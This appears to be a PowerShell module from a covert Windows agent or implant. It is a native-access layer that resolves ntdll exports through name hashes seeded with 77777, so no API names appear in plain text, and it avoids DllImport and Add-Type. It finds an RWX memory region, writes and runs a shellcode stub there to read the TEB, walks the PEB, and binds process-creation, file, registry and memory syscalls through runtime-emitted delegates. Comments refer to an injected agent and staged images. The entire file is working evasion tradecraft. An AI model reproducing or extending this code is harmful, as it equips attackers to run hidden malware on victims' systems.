    # ── 20-kernel.ps1 ─ the native layer ─────────────────────────────────────────
    # ntdll is reached without one DllImport, Add-Type or compiler: the C# agent's chain,
    # transliterated.
    #   1. seed       ntdll's base from Process.Modules (System.dll's own kernel32/psapi
    #                 P/Invoke - the only non-ntdll touch in the release flavor)
    #   2. exports    ntdll's export directory is copied once and every name is hashed
    #                 (h = h*33 + upper(c), seed 77777) - the hashes below are the ONLY
    #                 form the names take in this file (alias table at the bottom)
    #   3. RWX        NtQueryVirtualMemory walks the address space for the first committed
    #                 non-image PAGE_EXECUTE_READWRITE region
    #   4. TEB        a 'mov rax, gs:[0x30]; ret' stub is written there, called through a
    #                 delegate, and the original bytes restored
    #   5. PEB        PEB = [TEB+0x60]; the loader's InMemoryOrderModuleList names every
    #                 other module
    # Every native call goes through a delegate type EMITTED at runtime (TypeBuilder over
    # MulticastDelegate) and bound with Marshal.GetDelegateForFunctionPointer. Calling
    # convention is the platform default; parameters are only blittable (pointers as
    # IntPtr, structs as byte[] or unmanaged memory).
    $ptrSize = [IntPtr]::Size
    $is64 = ($ptrSize -eq 8)
    $marshal = ResolveM 'System.Runtime.InteropServices.Marshal'
    $mdT = ResolveM 'System.MulticastDelegate'
    $script:ntdll = [IntPtr]::Zero
    $script:teb = [IntPtr]::Zero
    $script:peb = [IntPtr]::Zero
    $script:params = [IntPtr]::Zero
    $script:rwx = [IntPtr]::Zero
    # The NtFreeVirtualMemory shape that worked on this build ($true = without ZeroBits),
    # $null until the first release.
    $script:freeNoZero = $null
    $exports = @{}
    $K = @{}
    $delTypes = @{}
    $script:delSeq = 0
    $script:delMod = $null

    function PtrAdd([IntPtr]$p, [int]$off) {
        if ($is64) { return [IntPtr]($p.ToInt64() + $off) }
        return [IntPtr]($p.ToInt32() + $off)
    }
    function U64ToPtr([uint64]$v) {
        # A 32-bit IntPtr is an Int32 underneath: values above 0x7FFFFFFF wrap negative.
        if ($is64) { return [IntPtr]([int64]$v) }
        if ($v -ge [uint64]2147483648) { return [IntPtr]([int]([int64]$v - 4294967296)) }
        return [IntPtr]([int64]$v)
    }
    function PtrToU64([IntPtr]$p) {
        if ($is64) { return [uint64]($p.ToInt64()) }
        return [uint64]($p.ToInt32())
    }
    function MemRd16([IntPtr]$p, [int]$off) { return [int](@(CallStatic $marshal 'ReadInt16' @([IntPtr]$p, [int]$off))[0]) }
    # USHORT fields: Marshal.ReadInt16 sign-extends, so the mask restores 0..65535.
    function MemRdU16([IntPtr]$p, [int]$off) { return ([int](@(CallStatic $marshal 'ReadInt16' @([IntPtr]$p, [int]$off))[0]) -band 65535) }
    function MemRd32([IntPtr]$p, [int]$off) { return [int](@(CallStatic $marshal 'ReadInt32' @([IntPtr]$p, [int]$off))[0]) }
    function MemRdPtr([IntPtr]$p, [int]$off) { return [IntPtr](@(CallStatic $marshal 'ReadIntPtr' @([IntPtr]$p, [int]$off))[0]) }
    # Two WriteByte calls: Marshal.WriteInt16 has (ptr, off, char) and (ptr, off, int)
    # overloads and the binder cannot pick between them for an int argument.
    function MemWr16([IntPtr]$p, [int]$off, [int]$v) {
        $null = CallStatic $marshal 'WriteByte' @([IntPtr]$p, [int]$off, [byte]($v -band 255))
        $null = CallStatic $marshal 'WriteByte' @([IntPtr]$p, [int]($off + 1), [byte]([int][Math]::Floor($v / 256) -band 255))
    }
    function MemWr32([IntPtr]$p, [int]$off, [int]$v) { $null = CallStatic $marshal 'WriteInt32' @([IntPtr]$p, [int]$off, [int]$v) }
    function MemWr64([IntPtr]$p, [int]$off, [uint64]$v) { $null = CallStatic $marshal 'WriteInt64' @([IntPtr]$p, [int]$off, [int64]$v) }
    function MemWrPtr([IntPtr]$p, [int]$off, [IntPtr]$v) { $null = CallStatic $marshal 'WriteIntPtr' @([IntPtr]$p, [int]$off, [IntPtr]$v) }
    function MemWrBytes([IntPtr]$p, [int]$off, [byte[]]$b) { $null = CallStatic $marshal 'Copy' @([byte[]]$b, 0, (PtrAdd $p $off), $b.Length) }
    function MemRdBytes([IntPtr]$p, [byte[]]$b, [int]$n) { $null = CallStatic $marshal 'Copy' @([IntPtr]$p, [byte[]]$b, 0, [int]$n) }
    # A pointer-width field at offset $o of a byte[] struct, read at the process width.
    function RdPtr([byte[]]$b, [int]$o) {
        if ($is64) { return [IntPtr]([int64](RdU64 $b $o)) }
        return (U64ToPtr (RdU32 $b $o))
    }
    # Unmanaged memory, ZEROED: AllocHGlobal hands back recycled heap and every struct the
    # agent builds here leaves its pointer fields unset unless they carry a value.
    function MemAlloc([int]$n) {
        $p = [IntPtr](@(CallStatic $marshal 'AllocHGlobal' @([int]$n))[0])
        MemWrBytes $p 0 (New-Object 'byte[]' $n)
        return $p
    }
    function MemFree([IntPtr]$p) { $null = CallStatic $marshal 'FreeHGlobal' @([IntPtr]$p) }

    # ── emitted delegate types ──
    # Signature grammar: '<ret>|<params>' with codes  p IntPtr · i int32 · u uint32 ·
    # U uint64 · l int64 · b byte[] · y byte (UCHAR/BOOLEAN) · v void.
    function SigType($c) {
        # -ceq: 'u' (uint32) and 'U' (uint64) differ by case only.
        if ($c -ceq 'p') { return [IntPtr] }
        if ($c -ceq 'i') { return [int] }
        if ($c -ceq 'u') { return [uint32] }
        if ($c -ceq 'U') { return [uint64] }
        if ($c -ceq 'l') { return [int64] }
        if ($c -ceq 'b') { return [byte[]] }
        if ($c -ceq 'y') { return [byte] }
        return (ResolveM 'System.Void')
    }
    function GetDelType($sig) {
        if ($delTypes.ContainsKey($sig)) { return $delTypes[$sig] }
        if (-not $script:delMod) {
            $ad = @(CallStatic (ResolveM 'System.AppDomain') 'get_CurrentDomain' $null)[0]
            $an = New-Object 'System.Reflection.AssemblyName'
            $an.Name = 'NtApi'
            $acc = EnumVal (ResolveM 'System.Reflection.Emit.AssemblyBuilderAccess') 'Run'
            $script:delMod = $ad.DefineDynamicAssembly($an, $acc).DefineDynamicModule('NtApi')
        }
        $parts = $sig.Split('|')
        $retT = SigType $parts[0]
        $pl = New-Object 'System.Collections.ArrayList'
        foreach ($c in $parts[1].ToCharArray()) { if ($c -ne ',') { $null = $pl.Add((SigType ([string]$c))) } }
        $ptypes = [Type[]]($pl.ToArray([Type]))
        $script:delSeq++
        # A delegate's constructor and Invoke carry no IL: both are implemented by the
        # runtime (MethodImplAttributes.Runtime), which builds the marshaling stub from the
        # signature alone - the one Reflection.Emit shape a delegate type can take.
        $tAttr = EnumVal (ResolveM 'System.Reflection.TypeAttributes') 'Public,Sealed'
        $cAttr = EnumVal (ResolveM 'System.Reflection.MethodAttributes') 'RTSpecialName,HideBySig,Public'
        $iAttr = EnumVal (ResolveM 'System.Reflection.MethodAttributes') 'Public,HideBySig,NewSlot,Virtual'
        $rt = EnumVal (ResolveM 'System.Reflection.MethodImplAttributes') 'Runtime'
        $cc = @(GetFieldS (ResolveM 'System.Reflection.CallingConventions') 'Standard')[0]
        $tb = $script:delMod.DefineType(('D' + $script:delSeq), $tAttr, $mdT)
        $cb = $tb.DefineConstructor($cAttr, $cc, [Type[]]@([object], [IntPtr]))
        $cb.SetImplementationFlags($rt)
        $mb = $tb.DefineMethod('Invoke', $iAttr, [Type]$retT, $ptypes)
        $mb.SetImplementationFlags($rt)
        $type = $tb.CreateType()
        $delTypes[$sig] = $type
        return $type
    }
    # Bind one resolved export address to a delegate of the given signature.
    function BindPtr([IntPtr]$fp, $sig) {
        $t = GetDelType $sig
        return @(CallStatic $marshal 'GetDelegateForFunctionPointer' @([IntPtr]$fp, [Type]$t))[0]
    }
    # Bind an ntdll export by name hash.
    function BindNt([uint32]$hashv, $sig) {
        $fp = $exports[$hashv]
        if (-not $fp) { throw ('ntdll export missing: ' + $hashv) }
        return (BindPtr $fp $sig)
    }
    # One native call. $a is the argument array - every element already CAST to its
    # parameter type at the call site (the CLR2 binder refuses wrapped values).
    function Nc($d, [object[]]$a) { return $d.DynamicInvoke($a) }

    # ── exports ──
    function Build-ExportTable([IntPtr]$mod) {
        $lf = MemRd32 $mod 60
        $opt = PtrAdd $mod ($lf + 24)
        $eo = 112
        if ((MemRd16 $opt 0) -eq 267) { $eo = 96 }
        $expRva = [uint32](MemRd32 $opt $eo)
        $expSize = [int](MemRd32 $opt ($eo + 4))
        if ($expRva -le 0 -or $expSize -le 0) { return }
        $buf = New-Object 'byte[]' $expSize
        MemRdBytes (PtrAdd $mod ([int]$expRva)) $buf $expSize
        $nNames = [uint32](RdU32 $buf 24)
        $fOff = [int](RdU32 $buf 28) - [int]$expRva
        $nOff = [int](RdU32 $buf 32) - [int]$expRva
        $oOff = [int](RdU32 $buf 36) - [int]$expRva
        $end = [uint32]($expRva + [uint32]$expSize)
        $ii = [uint32]0
        while ($ii -lt $nNames) {
            $i4 = [int]($ii * [uint32]4)
            $i2 = [int]($ii * [uint32]2)
            $ii = $ii + [uint32]1
            $nameRva = RdU32 $buf ($nOff + $i4)
            if ($nameRva -lt $expRva -or $nameRva -ge $end) { continue }
            $o = [int]($nameRva - $expRva)
            $hv = [uint64]77777
            while ($buf[$o] -ne 0) {
                $ch = [int]$buf[$o]
                if ($ch -ge 97 -and $ch -le 122) { $ch = $ch - 32 }
                $hv = (($hv * [uint64]33) + [uint64]$ch) -band [uint64]4294967295
                $o++
            }
            $ord = [int](RdU16 $buf ($oOff + $i2))
            $fr = RdU32 $buf ($fOff + ($ord * 4))
            if ($fr -ge $expRva -and $fr -lt $end) { continue }
            $exports[[uint32]$hv] = PtrAdd $mod ([int]$fr)
        }
    }

    # ── RWX scan + TEB stub ──
    function Find-Rwx {
        # MEMORY_BASIC_INFORMATION. x64: 48 bytes - BaseAddress @0 (8), RegionSize @24,
        # State @32, Protect @36, Type @40. x86: BaseAddress @0 (4), RegionSize @12, State
        # @16, Protect @20, Type @24 - except the two Windows 10 releases that carried a
        # WORD PartitionId (1709-1809), where RegionSize starts at 16. A 64-byte buffer fits
        # every form; one query tells the x86 layouts apart (a Protect word is never a
        # legal State value). Pointer-width fields read at the process width.
        $mbi = New-Object 'byte[]' 64
        $oRegion = 24; $oState = 32; $oProtect = 36; $oType = 40
        $max = [uint64]140737488355327
        if (-not $is64) {
            $oRegion = 12; $oState = 16; $oProtect = 20; $oType = 24
            $max = [uint64]2147483647
            $st0 = [int](Nc $K.qvm @([IntPtr](-1), [IntPtr]65536, 0, [byte[]]$mbi, [uint32]64, [IntPtr]::Zero))
            if ($st0 -ge 0) {
                $sb = RdU32 $mbi 20
                if ($sb -eq [uint32]4096 -or $sb -eq [uint32]8192 -or $sb -eq [uint32]65536) { $oRegion = 16; $oState = 20; $oProtect = 24; $oType = 28 }
            }
        }
        $qvm = $K.qvm
        $neg = [IntPtr](-1)
        $zero = [IntPtr]::Zero
        $addr = [uint64]65536
        while ($addr -lt $max) {
            $st = [int](Nc $qvm @([IntPtr]$neg, (U64ToPtr $addr), 0, [byte[]]$mbi, [uint32]64, [IntPtr]$zero))
            if ($st -ne 0) { break }
            $basev = [uint64]0
            $rsize = [uint64]0
            if ($is64) { $basev = RdU64 $mbi 0; $rsize = RdU64 $mbi $oRegion } else { $basev = RdU32 $mbi 0; $rsize = RdU32 $mbi $oRegion }
            $prot = RdU32 $mbi $oProtect
            if ((RdU32 $mbi $oState) -eq [uint32]4096 -and ($prot -band [uint32]255) -eq [uint32]64 -and ($prot -band [uint32]256) -eq 0 -and (RdU32 $mbi $oType) -ne [uint32]16777216) {
                return (U64ToPtr $basev)
            }
            $next = $basev + $rsize
            if ($next -le $addr) { $next = $addr + [uint64]4096 }
            $addr = $next
        }
        return [IntPtr]::Zero
    }
    function Get-Teb {
        $rwx = $script:rwx
        if ($rwx -eq [IntPtr]::Zero) { return [IntPtr]::Zero }
        # mov rax, gs:[0x30]; ret   /   mov eax, fs:[0x18]; ret
        $asm = [byte[]](101, 72, 161, 48, 0, 0, 0, 0, 0, 0, 0, 195)
        if (-not $is64) { $asm = [byte[]](100, 161, 24, 0, 0, 0, 195) }
        $saved = New-Object 'byte[]' $asm.Length
        MemRdBytes $rwx $saved $asm.Length
        $teb = [IntPtr]::Zero
        try {
            MemWrBytes $rwx 0 $asm
            $d = BindPtr $rwx 'p|'
            $teb = [IntPtr](Nc $d @())
        } finally {
            MemWrBytes $rwx 0 $saved
        }
        return $teb
    }

    # ── PEB / loader ──
    function Off-Peb($x64, $x86) { if ($is64) { return $x64 }; return $x86 }
    function Get-ModuleBaseFromPeb([uint32]$nameHash) {
        $ldr = MemRdPtr $script:peb (Off-Peb 24 12)
        $head = PtrAdd $ldr (Off-Peb 32 20)
        $node = MemRdPtr $head 0
        $oEntry = 16; $oDllBase = 48; $oNameLen = 88; $oNameBuf = 96
        if (-not $is64) { $oEntry = 8; $oDllBase = 24; $oNameLen = 44; $oNameBuf = 48 }
        $guard = 0
        while ($node -ne [IntPtr]::Zero -and $node -ne $head -and $guard -lt 512) {
            $guard++
            $entry = PtrAdd $node (-$oEntry)
            $nameLen = [int](MemRd16 $entry $oNameLen)
            $buf = MemRdPtr $entry $oNameBuf
            if ($nameLen -gt 0 -and $nameLen -lt 1040 -and $buf -ne [IntPtr]::Zero) {
                $nb = New-Object 'byte[]' $nameLen
                MemRdBytes $buf $nb $nameLen
                $hv = [uint64]77777
                $ci = 0
                while ($ci -lt $nameLen) {
                    $ch = [int]([BitConverter]::ToUInt16($nb, $ci))
                    if ($ch -ge 97 -and $ch -le 122) { $ch = $ch - 32 }
                    $hv = (($hv * [uint64]33) + [uint64]$ch) -band [uint64]4294967295
                    $ci = $ci + 2
                }
                if ([uint32]$hv -eq $nameHash) { return (MemRdPtr $entry $oDllBase) }
            }
            $node = MemRdPtr $node 0
        }
        return [IntPtr]::Zero
    }

    # ── the bootstrap ──
    function Init-Ntdll {
        $procT = ResolveS 'System.Diagnostics.Process'
        $proc = @(CallStatic $procT 'GetCurrentProcess' $null)[0]
        $mods = @(GetProp $proc 'Modules')[0]
        $base = [IntPtr]::Zero
        foreach ($m in $mods) {
            if (('' + @(GetProp $m 'ModuleName')[0]) -ieq 'ntdll.dll') { $base = [IntPtr](@(GetProp $m 'BaseAddress')[0]) }
        }
        if ($base -eq [IntPtr]::Zero) { return $false }
        Build-ExportTable $base
        $K.qvm = BindNt 4077560105 'i|p,p,i,b,u,p'             # NtQueryVirtualMemory
        $script:rwx = Find-Rwx
        $script:teb = Get-Teb
        if ($script:teb -eq [IntPtr]::Zero) { return $false }
        $script:peb = MemRdPtr $script:teb (Off-Peb 96 48)
        if ($script:peb -eq [IntPtr]::Zero) { return $false }
        $script:params = MemRdPtr $script:peb (Off-Peb 32 16)
        $script:ntdll = Get-ModuleBaseFromPeb 4213485881          # ntdll.dll
        if ($script:ntdll -ne $base) { $script:ntdll = $base }
        return $true
    }
    # [system call] wrappers shared by several layers -----------------------------
    function New-Iosb { return ,(New-Object 'byte[]' (2 * $ptrSize)) }
    # IO_STATUS_BLOCK is 16 bytes on x64 (NTSTATUS padded to a pointer) and 8 on x86:
    # Information always sits at the pointer width, and is pointer sized.
    function Iosb-Info([byte[]]$iosb) {
        if ($is64) { return [uint64](RdU64 $iosb 8) }
        return [uint32](RdU32 $iosb 4)
    }
    function Nt-Close([IntPtr]$h) { if ($h -ne [IntPtr]::Zero -and $h -ne [IntPtr](-1)) { $null = Nc $K.close @([IntPtr]$h) } }
    # Releases a block NtAllocateVirtualMemory committed (MEM_RELEASE, so the size is 0):
    # the image a native upgrade staged when the injected agent did not take the thread.
    # Returns the NTSTATUS. NtFreeVirtualMemory takes two shapes by build - a ZeroBits slot
    # before the size, and none: Server 2022 (build 20348) and newer take the one without, and
    # where the change lies below that is not pinned down. So the shape is tried, never
    # assumed - a shape the build does not take answers an error and touches nothing - and
    # the shape that worked is kept.
    # 64-bit tries the shape without ZeroBits first: the arguments ride in registers there,
    # so a wrong shape is harmless whichever side it is on. 32-bit passes them on a stack the
    # syscall pops itself, so it tries the shape WITH ZeroBits first unless the build is known
    # to take the other: the one wrong call it can make is that one.
    function Nt-Free([IntPtr]$p) {
        if ($script:freeNoZero -ne $null) { return (Nt-FreeShape $p $script:freeNoZero) }
        $noZeroFirst = $is64
        if (-not $is64) { $noZeroFirst = (MemRdU16 $script:peb (Off-Peb 288 172)) -ge 20348 }
        $st = -1
        foreach ($noZero in @($noZeroFirst, (-not $noZeroFirst))) {
            $st = Nt-FreeShape $p $noZero
            if ($st -ge 0) { $script:freeNoZero = $noZero; return $st }
        }
        return $st
    }
    # One NtFreeVirtualMemory call in one shape: without the ZeroBits slot, or with it.
    function Nt-FreeShape([IntPtr]$p, [bool]$noZero) {
        $base = New-Object 'byte[]' $ptrSize
        $sz = New-Object 'byte[]' $ptrSize
        CopyBytes (U64Bytes (PtrToU64 $p)) 0 $base 0 $ptrSize
        if ($noZero) { return [int](Nc $K.fvm4 @([IntPtr](-1), [byte[]]$base, [byte[]]$sz, [uint32]32768)) }
        return [int](Nc $K.fvm5 @([IntPtr](-1), [byte[]]$base, [IntPtr]::Zero, [byte[]]$sz, [uint32]32768))
    }
    # Binds every ntdll export the agent uses. Alias → export name (the number is the
    # export-name hash, seed 77777):
    #   close NtClose · avm NtAllocateVirtualMemory · fvm4 / fvm5 NtFreeVirtualMemory ·
    #   qip NtQueryInformationProcess · qvm NtQueryVirtualMemory ·
    #   qsi NtQuerySystemInformation · cev NtCreateEvent · wfs NtWaitForSingleObject ·
    #   dio NtDeviceIoControlFile · crf NtCreateFile · opf NtOpenFile ·
    #   qdf NtQueryDirectoryFile · rdf NtReadFile · wrf NtWriteFile · qif NtQueryInformationFile ·
    #   sif NtSetInformationFile · qvf NtQueryVolumeInformationFile · okey NtOpenKey ·
    #   qvkey NtQueryValueKey · d2n RtlDosPathNameToNtPathName_U · fus RtlFreeUnicodeString ·
    #   gver RtlGetVersion · root RtlGetNtSystemRoot · exit RtlExitUserProcess ·
    #   npf NtCreateNamedPipeFile · cup NtCreateUserProcess · cpp RtlCreateProcessParametersEx ·
    #   dpp RtlDestroyProcessParameters · term NtTerminateProcess · dly NtDelayExecution ·
    #   diom NtDeviceIoControlFile (unmanaged buffers) · resev NtResetEvent
    # ULONG parameters are 'u' (32-bit) everywhere: on x86 a 64-bit slot shifts every later
    # stack argument, which is invisible on x64 (register args) and fatal under WOW64.
    function Init-Ntbind {
        $K.close = BindNt 164389865 'i|p'
        $K.avm = BindNt 109203000 'i|p,b,p,b,u,u'
        # the same export under both arities: without ZeroBits (24H2 and newer) and with it
        $K.fvm4 = BindNt 5412181 'i|p,b,b,u'
        $K.fvm5 = BindNt 5412181 'i|p,b,p,b,u'
        $K.qvm = BindNt 4077560105 'i|p,p,i,b,u,p'
        $K.qip = BindNt 1440052750 'i|p,i,b,u,p'
        $K.qsi = BindNt 1788049396 'i|i,b,u,p'
        $K.cev = BindNt 528247177 'i|b,u,p,i,y'
        $K.wfs = BindNt 338484872 'i|p,y,p'
        $K.dio = BindNt 827740188 'i|p,p,p,p,b,u,b,u,b,u'
        $K.crf = BindNt 1447685255 'i|b,u,p,b,p,u,u,u,u,p,u'
        $K.opf = BindNt 2892493061 'i|b,u,p,b,u,u'
        $K.qdf = BindNt 1843317310 'i|p,p,p,p,b,b,u,i,y,p,y'
        $K.rdf = BindNt 409156559 'i|p,p,p,p,b,b,u,p,p'
        $K.wrf = BindNt 4154548478 'i|p,p,p,p,b,b,u,p,p'
        $K.qif = BindNt 1576655343 'i|p,b,b,u,i'
        $K.sif = BindNt 2960049989 'i|p,b,b,u,i'
        $K.qvf = BindNt 1036012583 'i|p,b,b,u,i'
        $K.okey = BindNt 1389161870 'i|b,u,p'
        $K.qvkey = BindNt 3416947311 'i|p,p,i,b,u,p'
        $K.d2n = BindNt 2327196222 'y|b,b,p,p'
        $K.fus = BindNt 1141000291 'v|b'
        $K.gver = BindNt 75997993 'i|b'
        $K.root = BindNt 1028174606 'p|'
        $K.exit = BindNt 2198134011 'v|i'
        $K.npf = BindNt 1226889338 'i|b,u,p,b,u,u,u,u,u,u,u,u,u,p'
        $K.cup = BindNt 756952773 'i|b,b,u,u,p,p,u,u,p,p,p'
        $K.cpp = BindNt 3001404071 'i|b,p,p,p,p,p,p,p,p,p,u'
        $K.dpp = BindNt 2063286400 'v|p'
        $K.term = BindNt 3515282203 'i|p,i'
        $K.dly = BindNt 4265503094 'i|y,p'
        # the same call with every buffer in unmanaged memory (an I/O that stays pending
        # keeps writing into them after the call returns)
        $K.diom = BindNt 827740188 'i|p,p,p,p,p,u,p,u,p,u'
        $K.resev = BindNt 3357670680 'i|p,p'
    }
